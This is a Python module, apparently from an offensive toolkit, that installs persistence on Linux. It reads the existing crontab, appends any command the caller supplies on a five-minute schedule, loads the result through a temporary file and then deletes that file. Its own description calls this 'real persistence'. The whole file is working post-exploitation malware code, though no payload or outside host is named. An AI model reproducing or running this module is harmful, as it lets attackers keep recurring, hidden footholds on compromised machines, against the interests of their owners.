import os
import subprocess
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class PersistenceCron:
    def __init__(self, logger=None):
        self.name = "Cron Persistence"
        self.description = "Establish real persistence via Linux cron jobs"
        self.target_os = "Linux"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def install(self, command: str, schedule: str = "*/5 * * * *") -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {},
            "persistence_id": None
        }
        
        try:
            if self.logger:
                self.logger.log(f"Installing Cron Persistence", LogLevel.WARNING, indent=1)
                self.logger.log(f"Schedule: {schedule}", LogLevel.INFO, indent=2)
                self.logger.log(f"Command: {command}", LogLevel.INFO, indent=2)
            
            persistence_result = self._create_cron_job(command, schedule)
            
            if persistence_result:
                results["status"] = "successful"
                results["details"]["persistence_installed"] = True
                results["details"]["schedule"] = schedule
                results["details"]["command"] = command
                results["details"]["method"] = "crontab"
                results["persistence_id"] = f"cron_{schedule}_{hash(command) % 10000}"
                
                if self.logger:
                    self.logger.log(f"Persistence installed successfully", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Cron job creation failed"
                if self.logger:
                    self.logger.log(f"Failed to install persistence", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _create_cron_job(self, command: str, schedule: str) -> bool:
        try:
            cron_entry = f"{schedule} {command}"
            
            crontab_file = os.path.expanduser("~/.cron_job_install")
            
            try:
                result = subprocess.run(
                    ["crontab", "-l"],
                    capture_output=True,
                    timeout=5,
                    text=True
                )
                existing_crons = result.stdout if result.returncode == 0 else ""
            except:
                existing_crons = ""
            
            new_crontab = existing_crons + cron_entry + "\n"
            
            with open(crontab_file, 'w') as f:
                f.write(new_crontab)
            
            result = subprocess.run(
                ["crontab", crontab_file],
                capture_output=True,
                timeout=5
            )
            
            if os.path.exists(crontab_file):
                os.remove(crontab_file)
            
            return result.returncode == 0
            
        except:
            return False

persist_module = PersistenceCron()
